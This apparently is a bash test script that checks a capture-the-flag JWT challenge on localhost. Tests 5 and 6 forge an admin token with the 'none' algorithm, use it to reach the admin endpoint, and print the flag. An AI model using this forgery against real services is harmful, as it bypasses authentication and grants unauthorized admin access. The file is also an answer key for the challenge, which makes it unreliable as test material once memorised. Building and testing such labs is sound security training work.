#!/bin/bash

# Token Time Travel - Test Script
# Validates the challenge is working correctly

set -e

BASE_URL="http://localhost:8088"
BOLD='\033[1m'
GREEN='\033[0;32m'
RED='\033[0;31m'
YELLOW='\033[1;33m'
NC='\033[0m' # No Color

echo -e "${BOLD}🧪 Testing Token Time Travel Challenge${NC}"
echo "=========================================="

# Test 1: Check if service is running
echo -n "Test 1: Service availability... "
if curl -s -f "${BASE_URL}/" > /dev/null; then
    echo -e "${GREEN}✓ PASS${NC}"
else
    echo -e "${RED}✗ FAIL${NC}"
    echo "Error: Service is not running on ${BASE_URL}"
    exit 1
fi

# Test 2: Login endpoint
echo -n "Test 2: Login endpoint... "
LOGIN_RESPONSE=$(curl -s -X POST "${BASE_URL}/api/login" \
    -H "Content-Type: application/json" \
    -d '{"username":"testuser"}')

if echo "$LOGIN_RESPONSE" | grep -q "token"; then
    echo -e "${GREEN}✓ PASS${NC}"
    TOKEN=$(echo "$LOGIN_RESPONSE" | grep -o '"token":"[^"]*' | cut -d'"' -f4)
else
    echo -e "${RED}✗ FAIL${NC}"
    echo "Response: $LOGIN_RESPONSE"
    exit 1
fi

# Test 3: Token verification endpoint
echo -n "Test 3: Token verification... "
VERIFY_RESPONSE=$(curl -s -X POST "${BASE_URL}/api/verify" \
    -H "Content-Type: application/json" \
    -d "{\"token\":\"${TOKEN}\"}")

if echo "$VERIFY_RESPONSE" | grep -q "role.*user"; then
    echo -e "${GREEN}✓ PASS${NC}"
else
    echo -e "${RED}✗ FAIL${NC}"
    echo "Response: $VERIFY_RESPONSE"
    exit 1
fi

# Test 4: Admin endpoint with user token (should fail)
echo -n "Test 4: Admin access with user token... "
ADMIN_RESPONSE=$(curl -s -X GET "${BASE_URL}/api/admin" \
    -H "Authorization: Bearer ${TOKEN}")

if echo "$ADMIN_RESPONSE" | grep -q "Access denied"; then
    echo -e "${GREEN}✓ PASS (correctly denied)${NC}"
else
    echo -e "${RED}✗ FAIL${NC}"
    echo "Response: $ADMIN_RESPONSE"
    exit 1
fi

# Test 5: Create forged token with "none" algorithm
echo -n "Test 5: Forging admin token... "

# Create the forged token using Python
FORGED_TOKEN=$(python3 -c "
import base64, json
h = base64.urlsafe_b64encode(json.dumps({'alg':'none','typ':'JWT'}, separators=(',',':')).encode()).rstrip(b'=').decode()
p = base64.urlsafe_b64encode(json.dumps({'username':'admin','role':'admin','iat':1698011000,'exp':9999999999,'nbf':1698011000}, separators=(',',':')).encode()).rstrip(b'=').decode()
print(f'{h}.{p}.')
")

if [ -n "$FORGED_TOKEN" ]; then
    echo -e "${GREEN}✓ PASS${NC}"
else
    echo -e "${RED}✗ FAIL${NC}"
    exit 1
fi

# Test 6: Admin access with forged token (should succeed)
echo -n "Test 6: Admin access with forged token... "
FLAG_RESPONSE=$(curl -s -X GET "${BASE_URL}/api/admin" \
    -H "Authorization: Bearer ${FORGED_TOKEN}")

if echo "$FLAG_RESPONSE" | grep -q "42BCN{jwt_t1m3_tr4v3l_m4st3r_2024}"; then
    echo -e "${GREEN}✓ PASS${NC}"
    echo ""
    echo -e "${YELLOW}🚩 Flag obtained: 42BCN{jwt_t1m3_tr4v3l_m4st3r_2024}${NC}"
else
    echo -e "${RED}✗ FAIL${NC}"
    echo "Response: $FLAG_RESPONSE"
    exit 1
fi

# Test 7: Public key endpoint (red herring)
echo -n "Test 7: Public key endpoint... "
PUBKEY_RESPONSE=$(curl -s "${BASE_URL}/api/pubkey")

if echo "$PUBKEY_RESPONSE" | grep -q "BEGIN PUBLIC KEY"; then
    echo -e "${GREEN}✓ PASS${NC}"
else
    echo -e "${RED}✗ FAIL${NC}"
    echo "Response: $PUBKEY_RESPONSE"
    exit 1
fi

echo ""
echo "=========================================="
echo -e "${GREEN}${BOLD}All tests passed! ✓${NC}"
echo "=========================================="
echo ""
echo "Challenge is working correctly!"
echo "Forged token used: ${FORGED_TOKEN}"
